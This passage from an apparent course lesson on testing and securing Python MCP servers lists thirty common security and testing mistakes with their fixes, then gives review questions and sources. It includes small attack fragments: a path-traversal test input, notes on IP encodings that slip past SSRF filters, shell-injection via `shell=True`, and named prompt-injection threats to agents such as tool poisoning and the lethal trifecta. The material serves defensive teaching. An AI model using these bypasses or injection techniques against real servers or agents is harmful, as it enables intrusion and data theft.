- Do not use in-memory tests to claim that authentication works. They cannot see it.
- Do not build HTTP and a token check for a server that only you run locally. The guidance for local servers is to use the `stdio` transport. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- Do not write your own IP address filter to block private ranges. The guide warns against it. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))
- Do not use `raise_exceptions=True` outside tests. The docs say it has no meaning in production code. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))
- (added 2026-11, deepening) Do not add HMAC to a `requestState` where tampering can cause nothing worse than request failure. The spec allows leaving it out. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))
- (added 2026-11, deepening) Do not trust the sandbox of your tool for MCP servers without checking. Claude Code's sandbox covers Bash, not MCP servers. ([cc-sandbox](https://code.claude.com/docs/en/sandboxing))
- (added 2026-11, deepening) Do not use an in-process dict as a rate limiter for a multi-worker service. Team advice: use a shared store.
- (added 2026-11, deepening) Do not use an HTTP `429` for a limit if you want the model to wait and retry on its own. Team advice: a tool error lets the model read the message. The spec does not decide this. ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

---

## 8. Common mistakes

**1. Returning an error message instead of raising**

- *How to spot it:* a tool has `return "Error: ..."`. A test on the failure path shows `is_error` is `False`.
- *How to fix it:* `raise ToolError("...")`. Add a test that asserts `result.is_error`. ([errors](https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md))

**2. Copying internal error text into a `ToolError`**

- *How to spot it:* code such as `raise ToolError(f"... {exc}")` or `str(exc)` in a message. A leak test with a fake secret fails.
- *How to fix it:* write the message yourself. Generic errors to clients, details in your own logs. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**3. Writing the security test after the fix**

- *How to spot it:* the test has never been seen to fail. You cannot tell whether it detects anything.
- *How to fix it:* write the test first and run it against the unfixed code. (Content team's advice.)

**4. Checking only the text, or only `is_error`**

- *How to spot it:* a failure-path test has one assertion. It keeps passing after someone changes `raise` to `return`, or changes the message to something useless.
- *How to fix it:* assert on `is_error` and on the text separately. (Content team's advice.)

**5. Leaving out `raise_exceptions=True` in the fixture**

- *How to spot it:* a test fails with only "Internal server error" and no clue about the cause.
- *How to fix it:* open the client with `Client(mcp, raise_exceptions=True)` in tests. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

**6. Expecting a `ToolError` to raise in the test**

- *How to spot it:* the test wraps `call_tool` in `pytest.raises(ToolError)` and fails because nothing was raised.
- *How to fix it:* an exception inside a tool becomes a normal result. Assert on `result.is_error`. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

**7. Comparing a whole result without clearing `meta`**

- *How to spot it:* a whole-result comparison fails on a `meta` field you did not write.
- *How to fix it:* set `result.meta = None` before comparing, as the docs' example does, or assert on single fields. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

**8. Forgetting the async marker or the `anyio_backend` fixture**

- *How to spot it:* an `async def` test is skipped or errors before it reaches your code.
- *How to fix it:* add `@pytest.mark.anyio` to each async test and define the `anyio_backend` fixture. ([testing](https://py.sdk.modelcontextprotocol.io/get-started/testing/))

**9. Using in-memory tests as proof that authentication works**

- *How to spot it:* every test passes, yet nothing ever sent a request without a token.
- *How to fix it:* add a layer 3 check. `curl -i -X POST` on the MCP endpoint should print `401` with a `WWW-Authenticate` header. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**10. Accepting any token that looks valid**

- *How to spot it:* the verifier checks the signature and expiry but has no audience check. Or the server forwards the client's token to a downstream API.
- *How to fix it:* always validate the audience, and never pass the client's token through. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**11. Returning `401` when the key server is down**

- *How to spot it:* during an outage of the authorization server, every client is told its token is invalid.
- *How to fix it:* return `5xx`, not `401`, when the JWKS or introspection endpoint is unreachable. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**12. Wildcard scopes**

- *How to spot it:* scopes such as `files:*` or `admin:*`, every scope published in `scopes_supported`, or code that trusts the scopes claimed in a token without a server-side check.
- *How to fix it:* start with a minimal scope and raise it with targeted `WWW-Authenticate` `scope="..."` challenges. Check scopes on the server. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**13. Treating a handle as proof of identity**

- *How to spot it:* a tool takes an ID such as a basket ID and acts on it without checking who is calling.
- *How to fix it:* bind the handle to the user from the verified token (key `<user_id>:<handle>`), use random handles, and expire them. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**14. A real secret in a test file**

- *How to spot it:* a key that works appears in `test_server.py` or in the test output.
- *How to fix it:* use a made-up value, as `FAKE_KEY` does in section 5. (Content team's advice; topic 1.6 covers the rule.)

**15. Proxy with a static client ID and no per-client consent (added 2026-11)**

- *How to spot it:* dynamic registration is allowed, the third-party AS sets a consent cookie, and the proxy forwards without its own consent page. `redirect_uri` is matched by pattern.
- *How to fix it:* a per-user registry of approved `client_id` values, a consent page, exact `redirect_uri` match, single-use `state`. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**16. Forwarding the client's token downstream (added 2026-11)**

- *How to spot it:* the downstream call reuses the `Authorization` header it received.
- *How to fix it:* get a separate token for the downstream API. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**17. Writing your own IP filter for SSRF (added 2026-11)**

- *How to spot it:* string checks such as "starts with 10." or "equals 127.0.0.1".
- *How to fix it:* use a vetted library, validate each redirect hop, pin DNS resolution. Octal, hex and IPv4-mapped IPv6 forms slip past hand-written checks. ([best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**18. Skipping the `iss` check, or normalising it (added 2026-11)**

- *How to spot it:* the client never recorded the issuer, or compares with `.lower()` or strips a trailing slash. Or it relies on PKCE for mix-up protection.
- *How to fix it:* record the issuer before redirecting and compare by simple string equality. ([auth-spec](https://modelcontextprotocol.io/specification/draft/basic/authorization), [best-practices](https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices))

**19. Running a local HTTP server with no token and no host check (added 2026-11)**

- *How to spot it:* `mcp.run` is called with a changed `host` and no `transport_security`.
- *How to fix it:* prefer `stdio`. Otherwise require a token or a unix socket, and pass `TransportSecuritySettings` with `allowed_hosts` and `allowed_origins`. ([authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**20. Descriptions changed with no review (added 2026-11, deepening)**

- *How to spot it:* a pull request edits a docstring and no test fails. No pinned hash exists.
- *How to fix it:* add the contract test of part 5 and review every hash change. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html))

**21. Treating tool results as trusted (added 2026-11, deepening)**

- *How to spot it:* text from a ticket or web page is passed on or used to choose arguments for a write tool. One agent holds all three trifecta legs.
- *How to fix it:* treat every tool response as untrusted data, remove a leg, require human approval for sends and writes. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [willison](https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/))

**22. No rate limit, or a limit with no tests (added 2026-11, deepening)**

- *How to spot it:* a loop of 1,000 calls in a test all succeed. Or the limiter test uses `sleep`.
- *How to fix it:* a per-caller bucket with an injected clock (part 8). ([spec-tools](https://modelcontextprotocol.io/specification/2026-07-28/server/tools))

**23. Path check with the wrong tool (added 2026-11, deepening)**

- *How to spot it:* `startswith`, or `is_relative_to` on an unresolved path. `../data-evil` or a symlink passes.
- *How to fix it:* `resolve()` first, then `is_relative_to`. ([pathlib](https://docs.python.org/3/library/pathlib.html))

**24. `shell=True` with user text (added 2026-11, deepening)**

- *How to spot it:* `subprocess.run(f"... {value}", shell=True)`. The marker-file test creates the marker.
- *How to fix it:* pass a list and no shell. ([subprocess](https://docs.python.org/3/library/subprocess.html))

**25. Mounting the HTTP app with no lifespan (added 2026-11, deepening)**

- *How to spot it:* the first request fails with `RuntimeError: Task group is not initialized. Make sure to use run().`
- *How to fix it:* enter `mcp.session_manager.run()` in the host. ([asgi](https://py.sdk.modelcontextprotocol.io/run/asgi/))

**26. Real hostname and every request is `421` (added 2026-11, deepening)**

- *How to spot it:* log line "Invalid Host header: mcp.example.com"; the client shows `MCPError: Server returned an error response`.
- *How to fix it:* pass `TransportSecuritySettings(allowed_hosts=[host, host + ":*"], allowed_origins=[...])`. List both forms. ([troubleshooting](https://py.sdk.modelcontextprotocol.io/troubleshooting/index.md))

**27. Testing caller identity in memory (added 2026-11, deepening)**

- *How to spot it:* a test asserts a subject from `get_access_token()` and gets `None`.
- *How to fix it:* test at the HTTP layer, or pass the subject into a plain function. ([sdk-auth](https://py.sdk.modelcontextprotocol.io/run/authorization/))

**28. Unsigned `requestState` (added 2026-11, deepening)**

- *How to spot it:* state that carries a user, a price or a step in plain base64. Editing one byte changes the behaviour.
- *How to fix it:* HMAC or AEAD with principal, expiry and request id, plus server-side single use. ([mrtr](https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr))

**29. Logging full parameters including secrets (added 2026-11, deepening)**

- *How to spot it:* a `caplog` test finds a key or an `Authorization` value in a record.
- *How to fix it:* redact before logging, log the caller identity. ([owasp](https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html), [authorization](https://modelcontextprotocol.io/docs/tutorials/security/authorization))

**30. Trusting the Registry to mean "safe" (added 2026-11, deepening)**

- *How to spot it:* a server is installed because its namespace is verified. No version pin or review.
- *How to fix it:* namespace verification is not code scanning. Pin, verify the name, review. ([registry](https://modelcontextprotocol.io/registry/about))

---

## 9. Explain it back

Answer each in your own words, without looking at the lesson. Write your answers down. Vague answers will be challenged.

1. A test calls `get_ticket` with an ID that does not exist. Describe what the caller receives in each of these three versions of the tool: it raises `ToolError`, it lets a `LookupError` escape, it returns the string "Error: not found". For each one, say what `is_error` is and what text the client sees. Then say which version leaked the key in section 5 and why error masking did not help.
2. Your in-memory tests all pass. A colleague says "so authentication works". Explain why that does not follow. Name what the in-memory client leaves out, what you would run instead, and what output would convince you.
3. Pick three risks from the table in section 6 that apply to your own 5.3 or 5.6 server. For each, say how an attacker would use it, what the mitigation is, and whether you could prove the fix with an in-memory test. Then explain why you should watch the security test fail before you fix the code.

4. (added 2026-11) For each of the five named attacks (confused deputy, token passthrough, SSRF, mix-up, local server compromise), say in your own words what the attacker does, the one fix, and whether your own server could face it. Then explain why PKCE does not stop a mix-up attack.

5. (added 2026-11, deepening) Explain tool poisoning, rug pull and tool shadowing in your own words, with one example each. Say who documents them (and who does not), and the fix for each. Then describe the test you would write to notice a changed description in your own server.
6. (added 2026-11, deepening) Name the three legs of the lethal trifecta. For your ticket server in a real deployment, say which legs it supplies and which leg you would remove. Explain why "label the text as untrusted" is not enough.
7. (added 2026-11, deepening) A tool returns `requestState` to the client. Say what an attacker could do with it, what the spec requires the server to do, what three things you would bind inside it, and what HMAC still does not give you. Then explain why `get_access_token()` makes an in-memory test unable to check caller identity, and what you would use instead.

---

## 10. Sources

All taken from this topic's `resources.md`.

- Python SDK: Testing (short name: testing) — https://py.sdk.modelcontextprotocol.io/get-started/testing/
- Python SDK: Handling errors (errors) — https://py.sdk.modelcontextprotocol.io/servers/handling-errors/index.md
- MCP Tools specification, revision 2026-07-28 (spec-tools) — https://modelcontextprotocol.io/specification/2026-07-28/server/tools
- MCP Security Best Practices (best-practices) — https://modelcontextprotocol.io/docs/tutorials/security/security_best_practices
- Understanding Authorization in MCP (authorization) — https://modelcontextprotocol.io/docs/tutorials/security/authorization
- MCP Inspector (inspector) — https://modelcontextprotocol.io/docs/tools/inspector
- MCP Authorization specification, draft (auth-spec, added 2026-11) — https://modelcontextprotocol.io/specification/draft/basic/authorization
- Python SDK README (README) — https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/README.md (opened 2026-11-26 for `mcp dev` and the example URL)
- Python SDK: Client (client) — https://py.sdk.modelcontextprotocol.io/client/ (resources.md fact 31)
- `mcp` on PyPI — https://pypi.org/project/mcp/ (version 2.3.0, released Oct 2, 2026)

Sources added in the 2026-11 deepening (all opened 2026-11-27 per resources.md):

- OWASP MCP Security Cheat Sheet (owasp) — https://cheatsheetseries.owasp.org/cheatsheets/MCP_Security_Cheat_Sheet.html
- Invariant Labs: MCP Security Notification (invariant) — https://invariantlabs.ai/blog/mcp-security-notification
- The lethal trifecta, Simon Willison (willison) — https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
- MCP Multi Round-Trip Requests spec (mrtr) — https://modelcontextprotocol.io/specification/2026-07-28/basic/patterns/mrtr
- Python SDK: Add to an existing app (asgi) — https://py.sdk.modelcontextprotocol.io/run/asgi/
- Python SDK: Troubleshooting (troubleshooting) — https://py.sdk.modelcontextprotocol.io/troubleshooting/index.md
- Python SDK: Authorization (sdk-auth) — https://py.sdk.modelcontextprotocol.io/run/authorization/
- SDK test file `test_streamable_http_security.py` (sdk-test) — https://raw.githubusercontent.com/modelcontextprotocol/python-sdk/main/tests/server/test_streamable_http_security.py
- python-sdk issue 3494 (issue-3494) — https://github.com/modelcontextprotocol/python-sdk/issues/3494
- MCP client best practices, 2025-11-25 docs (client-bp) — https://modelcontextprotocol.io/docs/2025-11-25/develop/clients/client-best-practices
- The MCP Registry (registry) — https://modelcontextprotocol.io/registry/about
- Claude Code sandboxing (cc-sandbox) — https://code.claude.com/docs/en/sandboxing
- Hypothesis quickstart (hypothesis) — https://hypothesis.readthedocs.io/en/latest/quickstart.html
- RESPX (respx) — https://lundberg.github.io/respx/
- MDN 429 Too Many Requests (mdn-429) — https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Status/429
- Python `subprocess` (subprocess) — https://docs.python.org/3/library/subprocess.html
- Python `pathlib` (pathlib) — https://docs.python.org/3/library/pathlib.html
- Python re (re) — https://docs.python.org/3/library/re.html
- Python base64 (base64) — https://docs.python.org/3/library/base64.html
- RFC 4648 section 3.5, Canonical Encoding (rfc4648) — https://www.rfc-editor.org/rfc/rfc4648.html (section 3.5; resources.md fact 96)

Earlier note, now superseded: the Invariant Labs article was removed in the first 2026-11 rebuild and was re-opened on 2026-11-27 for the deepening.

resources.md notes that these pages were read through a tool that returns a processed summary, not raw text.

**Listing tools from a test.** The client page shows `result = await client.list_tools()`, then `for tool in result.tools:` with `tool.name`, `tool.title`, `tool.description` and `tool.input_schema`. It says "`list_tools()` returns a `ListToolsResult`; the tools are in `.tools`." ([client](https://py.sdk.modelcontextprotocol.io/client/))

**Not verified in the sources — check in the lab before relying on it**

- No code in this lesson was run by the content team. A checker ran sections 5 (Parts 1 to 4) and 6, and Parts 5, 6, 8, 10 and 11 (code-check.md; Part 7 as the lab step 28 test, block 41). The Part 9 `@given` test and the Part 7b auth test were not run. The ticket server and its four tests are adapted from the docs' examples, not copied.
- The claim "three tests pass and one fails before the fix" was observed by the checker (code-check.md, S2: 3 passed, 1 failed). Section 6's `JWTTokenVerifier` was only compile-checked.
- How the Python `Client` reports an unknown tool: see the observed note in section 4 (mcp 2.3.0 returned `is_error=True`, not an exception). The docs do not state this.
- The `list_tools` call is documented (see above), and section 5, part 5 uses it in a contract test. The checker ran that test (code-check.md block 01: with the placeholder, 2 passed and 1 failed; with the pinned value, 3 passed). Check it against your installed SDK.
- That the SDK serves on port 8000 by default is not supported by any source. Use the port your server prints.
- (added 2026-11) The `check_iss` function in section 5, part 4 is our sketch of the `iss` table. resources.md gives no sample code for it.
- (added 2026-11) Not verified: the authorization `security-considerations` spec page, and any official way to test confused deputy or SSRF in Python. (The Invariant Labs article was re-opened 2026-11-27; see the deepening list below.)
- (added 2026-11, deepening) Not verified: any MCP spec rule that a client must re-approve changed tool definitions; any official rate-limit header, algorithm or MCP error code; any official recipe for testing rate limits, timeouts, or for fuzzing URI templates; whether `StreamingASGITransport` ships in the `mcp` wheel (the checker found it absent in 2.3.0; no docs page says so); whether a stock `httpx2` ASGI transport buffers streamed responses; whether RESPX works with `httpx2`; signed MCP artifacts, publisher verification beyond namespace auth, dependency scanning for MCP servers and `pip-audit` (team advice only); Docker or container recipes for MCP servers; the last 11,990 characters of the Claude Code sandboxing page; the elicitation page (form and URL mode rules); that `mcp` 2.3.0 is still current on 2026-11-27.
- (added 2026-11, deepening) The sample code in parts 5 to 11 is the content team's own design, written from the facts in section 3. It was not run by the content team; a checker ran Parts 5, 6, 8, 10 and 11 (code-check.md deepening run); Part 7b and the Part 9 `@given` test were not run. The wc `--` behaviour in part 6 is an assumption to check on your system.
- resources.md does not say which package provides the `anyio` pytest marker. The docs install only `pytest` and `inline-snapshot` next to `mcp`.
- resources.md does not say whether `is_error` is `False` or empty on a plain success. The example uses `assert not result.is_error`, which covers both.
- Python version: the SDK README says 3.11 or later and PyPI says `>=3.10`. Use 3.11 or later.
- The SDK migration guide and older test helpers were not opened. The 5.3 and 5.6 lessons use `MCPServer`, so the `FastMCP` concern applies only to servers you built on an older SDK.
- The Inspector's CLI page (exit codes, CI recipes) was not opened, and no Inspector version number was found. The Inspector command for listing tools is shown only for a Node.js server.
- The `mcp.run` path for `Host` and `Origin` checks is from the authorization page. The `streamable_http_app` path is from the asgi and troubleshooting pages (resources.md facts 53 and 54). The docs do not say that `streamable_http_app()` accepts `transport_security=`; the checker observed that it does on mcp 2.3.0 (resources.md section 8). Check your installed version.
- No official doc was found for testing rate limits or timeouts in a Python MCP server.
